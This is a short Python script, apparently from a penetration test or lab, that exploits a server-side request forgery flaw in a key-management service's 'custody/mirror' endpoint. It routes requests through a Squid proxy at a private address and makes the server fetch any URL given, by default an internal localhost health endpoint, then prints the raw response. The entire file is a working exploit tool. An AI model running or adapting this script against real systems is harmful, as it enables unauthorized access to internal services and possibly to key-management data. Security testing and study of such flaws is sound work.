#!/usr/bin/env python3
"""Fetch a target URL through the Keystone KMS mirror SSRF (via Squid) and print the raw response."""
import sys
import urllib.error
import urllib.parse
import urllib.request

PROXY = 'http://192.168.140.250:8080'
BASE = 'http://192.168.140.41:8080/kms/v1/custody/mirror?target='
opener = urllib.request.build_opener(urllib.request.ProxyHandler({'http': PROXY, 'https': PROXY}))

target = sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:9900/healthz'
url = BASE + urllib.parse.quote(target, safe='')
try:
    with opener.open(url, timeout=20) as r:
        body = r.read(100000)
        print('HTTP', r.status)
        print(body[:4000].decode('utf-8', 'replace'))
except urllib.error.HTTPError as e:
    print('HTTP', e.code)
    print(e.read(2000).decode('utf-8', 'replace'))
except Exception as e:
    print('ERR', repr(e))
